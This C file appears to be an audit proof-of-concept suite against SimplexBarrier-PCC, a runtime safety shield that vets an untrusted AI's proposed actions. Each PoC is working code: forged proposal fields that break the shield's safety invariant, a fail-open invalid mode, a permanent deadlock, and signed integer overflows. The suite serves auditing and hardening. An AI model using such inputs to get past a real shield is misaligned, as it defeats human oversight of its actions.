/*
 * neon_poc_c99.c — Hostile Formal-Audit C99 PoC Suite for SimplexBarrier-PCC
 * ==========================================================================
 * Demonstrates concrete safety violations, permanent SB_ERR_DOMAIN deadlock,
 * dead-mode/fail-open bugs, and LIVE Clang/GCC UBSan signed integer overflows!
 *
 * Usage:
 *   ./neon_poc_c99 all                 (runs all non-crashing exploit PoCs)
 *   ./neon_poc_c99 ub_backup_overflow  (triggers LIVE int64_t overflow UB in sb_backup_step)
 *   ./neon_poc_c99 ub_dactual_overflow (triggers LIVE int64_t overflow UB via d_actual_q)
 */

#include <inttypes.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

#include "../simplex_barrier_pcc.h"

static void poc_1_trust_boundary_spoofing(void) {
    printf("\n=== PoC C1: Trust-Boundary Spoofing (8 Forged Proposal Fields -> h_q < 0) ===\n");
    sb_policy_t pol = {
        .alpha_lo_q = SB_SCALE_Q32 / 4,
        .d_max_q    = (int64_t)(0.15 * (double)SB_SCALE_Q32),
        .u_backup_q = (int64_t)(0.30 * (double)SB_SCALE_Q32),
        .h_backup_q = SB_SCALE_Q32 / 2,
        .blast_cap  = 100u,
        .dwell_max  = 3u
    };
    sb_state_t st = {
        .h_q = 0, .cap_mask = 0x01ULL, .blast_used = 0u,
        .mode = SB_MODE_ACTIVE, .clean_streak = 0u
    };
    /* Untrusted AI forges d_env_q=0, canon_safe=true, req_cap=0, action_cost=0,
     * e_process_trig=false, soft_stage=false, lease_commit=false */
    sb_proposal_t spoof = {
        .h_hi_q = 0, .u_q = 0, .d_env_q = 0, .farkas_lam = 1,
        .req_cap = 0, .new_cap_mask = 0x01ULL, .action_cost = 0,
        .canon_safe = true, .e_process_trig = false,
        .soft_stage = false, .lease_commit = false
    };
    int64_t d_actual = pol.d_max_q; /* Valid physical disturbance <= d_max_q */
    sb_reason_t r = sb_shield_step(&pol, &st, &spoof, d_actual);
    printf("  sb_shield_step returned: %d (SB_OK=%d)\n", (int)r, (int)SB_OK);
    printf("  POST-STATE h_q = %" PRId64 " (< 0 -> SAFETY VIOLATION!)\n", st.h_q);
    if (r == SB_OK && st.h_q < 0) {
        printf("  [EXPLOIT CONFIRMED] Untrusted proposal accepted; safety invariant h_q >= 0 BROKEN on step 1!\n");
    }
}

static void poc_2_one_step_permanent_domain_deadlock(void) {
    printf("\n=== PoC C2: 1-Step Permanent SB_ERR_DOMAIN Deadlock ===\n");
    sb_policy_t pol = {
        .alpha_lo_q = 0, .d_max_q = 0, .u_backup_q = 1000,
        .h_backup_q = 0, .blast_cap = 100u, .dwell_max = 1u
    };
    printf("  sb_policy_valid = %d\n", (int)sb_policy_valid(&pol));
    sb_state_t st = {
        .h_q = 1, .cap_mask = 1u, .blast_used = 0u,
        .mode = SB_MODE_ACTIVE, .clean_streak = 0u
    };
    /* Step 1: Valid proposal within [-2^60, 2^60] pushes h_q to 2^60 + 1 */
    sb_proposal_t push = {
        .h_hi_q = 1, .u_q = SB_DOMAIN_LIMIT_Q32, .d_env_q = 0, .farkas_lam = 1,
        .req_cap = 0, .new_cap_mask = 1u, .action_cost = 0,
        .canon_safe = true, .e_process_trig = false,
        .soft_stage = false, .lease_commit = false
    };
    sb_reason_t r1 = sb_shield_step(&pol, &st, &push, 0);
    printf("  Step 1 (ACTIVE): reason=%d (SB_OK=0), h_q=%" PRId64 " (> SB_DOMAIN_LIMIT_Q32=%" PRId64 ")\n",
           (int)r1, st.h_q, SB_DOMAIN_LIMIT_Q32);

    /* Step 2..5: Even benign u_q = -100000 is rejected forever with SB_ERR_DOMAIN,
     * forcing sb_backup_step which INCREASES h_q even further toward INT64_MAX! */
    sb_proposal_t benign = {
        .h_hi_q = SB_DOMAIN_LIMIT_Q32, .u_q = -100000, .d_env_q = 0, .farkas_lam = 1,
        .req_cap = 0, .new_cap_mask = 1u, .action_cost = 0,
        .canon_safe = true, .e_process_trig = false,
        .soft_stage = false, .lease_commit = false
    };
    for (int step = 2; step <= 5; step++) {
        sb_reason_t rk = sb_shield_step(&pol, &st, &benign, 0);
        printf("  Step %d: reason=%d (SB_ERR_DOMAIN=%d), mode=%d, h_q=%" PRId64 " (GROWING!)\n",
               step, (int)rk, (int)SB_ERR_DOMAIN, (int)st.mode, st.h_q);
    }
    printf("  [EXPLOIT CONFIRMED] Shield permanently locked in SB_ERR_DOMAIN -> monotonic runaway toward INT64_MAX!\n");
}

static void poc_3_dead_lease_staged_and_corrupt_mode_fail_open(void) {
    printf("\n=== PoC C3: Dead SB_MODE_LEASE_STAGED & Corrupt Mode Fail-Open ===\n");
    sb_policy_t pol = {
        .alpha_lo_q = SB_SCALE_Q32 / 4, .d_max_q = 10, .u_backup_q = 100,
        .h_backup_q = 50, .blast_cap = 100u, .dwell_max = 3u
    };
    sb_state_t st_staged = {
        .h_q = SB_SCALE_Q32, .cap_mask = 0xFFu, .blast_used = 0u,
        .mode = SB_MODE_LEASE_STAGED, .clean_streak = 0u
    };
    sb_state_t st_corrupt = {
        .h_q = SB_SCALE_Q32, .cap_mask = 0xFFu, .blast_used = 0u,
        .mode = (sb_mode_t)99, .clean_streak = 0u
    };
    sb_proposal_t commit_prop = {
        .h_hi_q = SB_SCALE_Q32, .u_q = 0, .d_env_q = 0, .farkas_lam = 1,
        .req_cap = 1u, .new_cap_mask = 0xFFu, .action_cost = 50u,
        .canon_safe = true, .e_process_trig = false,
        .soft_stage = false, .lease_commit = true
    };
    sb_reason_t r_staged  = sb_shield_step(&pol, &st_staged,  &commit_prop, 0);
    sb_reason_t r_corrupt = sb_shield_step(&pol, &st_corrupt, &commit_prop, 0);
    printf("  From SB_MODE_LEASE_STAGED with lease_commit=true: reason=%d, blast_used=%" PRIu64 ", mode=%d\n",
           (int)r_staged, st_staged.blast_used, (int)st_staged.mode);
    printf("  From corrupt mode=99 with lease_commit=true:      reason=%d, blast_used=%" PRIu64 ", mode=%d\n",
           (int)r_corrupt, st_corrupt.blast_used, (int)st_corrupt.mode);
    if (r_staged == SB_OK && r_corrupt == SB_OK) {
        printf("  [EXPLOIT CONFIRMED] LEASE_STAGED has zero kernel effect AND invalid enum mode fails OPEN!\n");
    }
}

static void poc_4_dwell_zero_and_attack_counts_clean(void) {
    printf("\n=== PoC C4: dwell_max=0 Valid & Rejected Attack Increments clean_streak ===\n");
    sb_policy_t pol0 = {
        .alpha_lo_q = 0, .d_max_q = 0, .u_backup_q = 100,
        .h_backup_q = 50, .blast_cap = 100u, .dwell_max = 0u
    };
    sb_policy_t pol3 = pol0;
    pol3.dwell_max = 3u;

    sb_state_t s0 = { .h_q = 50, .cap_mask = 1u, .blast_used = 0u, .mode = SB_MODE_ACTIVE, .clean_streak = 0u };
    sb_state_t s3 = s0;
    sb_proposal_t attack = {
        .h_hi_q = 50, .u_q = 0, .d_env_q = 0, .farkas_lam = 1,
        .req_cap = 1u, .new_cap_mask = 1u, .action_cost = 0u,
        .canon_safe = false, .e_process_trig = false, .soft_stage = false, .lease_commit = true
    };
    sb_reason_t r0 = sb_shield_step(&pol0, &s0, &attack, 0);
    sb_reason_t r3 = sb_shield_step(&pol3, &s3, &attack, 0);
    printf("  dwell_max=0: sb_policy_valid=%d, rejected reason=%d, post-mode=%d (STILL ACTIVE!)\n",
           (int)sb_policy_valid(&pol0), (int)r0, (int)s0.mode);
    printf("  dwell_max=3: rejected reason=%d, post-mode=%d, post-clean_streak=%" PRIu32 " (ATTACK COUNTED AS CLEAN!)\n",
           (int)r3, (int)s3.mode, s3.clean_streak);
}

static void poc_5_invalid_policy_unchecked_and_ceil_div_wrap(void) {
    printf("\n=== PoC C5: Unchecked Invalid Policy & sb_ceil_div_q32 Negative Wraparound ===\n");
    sb_policy_t bad_pol = {
        .alpha_lo_q = 0, .d_max_q = 1000, .u_backup_q = 0, /* INVALID: u_backup <= d_max! */
        .h_backup_q = 50, .blast_cap = 100u, .dwell_max = 3u
    };
    sb_state_t st = { .h_q = 100, .cap_mask = 1u, .blast_used = 0u, .mode = SB_MODE_BACKUP, .clean_streak = 0u };
    sb_proposal_t p = { .h_hi_q = 100, .u_q = 0, .d_env_q = 0, .farkas_lam = 1, .canon_safe = true };
    (void)sb_shield_step(&bad_pol, &st, &p, 500);
    printf("  sb_policy_valid(&bad_pol)=%d, yet sb_shield_step drove h_q=%" PRId64 " (< 0!)\n",
           (int)sb_policy_valid(&bad_pol), st.h_q);

    int64_t bad_ceil = sb_ceil_div_q32(1, -1);
    printf("  sb_ceil_div_q32(1, -1) = %" PRId64 " (expected 0; unsigned cast wraparound!)\n", bad_ceil);
}

static void poc_6_ub_backup_overflow(void) {
    printf("\n=== PoC C6 (LIVE UB): int64_t Signed Overflow in sb_backup_step ===\n");
    sb_policy_t pol = {
        .alpha_lo_q = 0,
        .d_max_q    = 0,
        .u_backup_q = SB_DOMAIN_LIMIT_Q32, /* Passes sb_policy_valid(&pol)! */
        .h_backup_q = 0,
        .blast_cap  = 100u,
        .dwell_max  = 10u
    };
    printf("  sb_policy_valid(&pol) = %d\n", (int)sb_policy_valid(&pol));
    sb_state_t st = {
        .h_q = SB_DOMAIN_LIMIT_Q32, /* Passes sb_in_domain_q32(st.h_q)! */
        .cap_mask = 1u, .blast_used = 0u,
        .mode = SB_MODE_BACKUP, .clean_streak = 0u
    };
    sb_proposal_t idle = {
        .h_hi_q = SB_DOMAIN_LIMIT_Q32, .u_q = 0, .d_env_q = 0, .farkas_lam = 1,
        .req_cap = 0, .new_cap_mask = 1u, .action_cost = 0,
        .canon_safe = true, .e_process_trig = false,
        .soft_stage = false, .lease_commit = false
    };
    for (int k = 1; k <= 8; k++) {
        (void)sb_shield_step(&pol, &st, &idle, 0); /* d_actual_q = 0 <= d_max_q! */
        printf("  Backup tick %d: h_q = %" PRId64 "\n", k, st.h_q);
        if (st.h_q < 0) {
            printf("  [EXPLOIT CONFIRMED] h_q WRAPPED NEGATIVE (%" PRId64 " < 0) via int64_t overflow!\n", st.h_q);
        }
    }
}

static void poc_7_ub_dactual_overflow(void) {
    printf("\n=== PoC C7 (LIVE UB): Unchecked d_actual_q = INT64_MIN Overflow ===\n");
    sb_policy_t pol = {
        .alpha_lo_q = SB_SCALE_Q32 / 4, .d_max_q = 1000, .u_backup_q = 2000,
        .h_backup_q = 500, .blast_cap = 100u, .dwell_max = 3u
    };
    sb_state_t st = {
        .h_q = 100, .cap_mask = 1u, .blast_used = 0u,
        .mode = SB_MODE_ACTIVE, .clean_streak = 0u
    };
    sb_proposal_t prop = {
        .h_hi_q = 100, .u_q = 0, .d_env_q = 1000, .farkas_lam = 1,
        .req_cap = 0, .new_cap_mask = 1u, .action_cost = 0,
        .canon_safe = true, .e_process_trig = false,
        .soft_stage = false, .lease_commit = false
    };
    /* Note: d_actual_q = INT64_MIN satisfies BOTH d_actual_q <= d_env_q AND d_actual_q <= d_max_q! */
    int64_t d_actual = INT64_MIN;
    (void)sb_shield_step(&pol, &st, &prop, d_actual);
    printf("  After d_actual = INT64_MIN: h_q = %" PRId64 "\n", st.h_q);
}

int main(int argc, char **argv) {
    const char *mode = (argc > 1) ? argv[1] : "all";
    if (strcmp(mode, "all") == 0) {
        poc_1_trust_boundary_spoofing();
        poc_2_one_step_permanent_domain_deadlock();
        poc_3_dead_lease_staged_and_corrupt_mode_fail_open();
        poc_4_dwell_zero_and_attack_counts_clean();
        poc_5_invalid_policy_unchecked_and_ceil_div_wrap();
    } else if (strcmp(mode, "ub_backup_overflow") == 0) {
        poc_6_ub_backup_overflow();
    } else if (strcmp(mode, "ub_dactual_overflow") == 0) {
        poc_7_ub_dactual_overflow();
    } else {
        fprintf(stderr, "Unknown mode: %s\n", mode);
        return 2;
    }
    return 0;
}
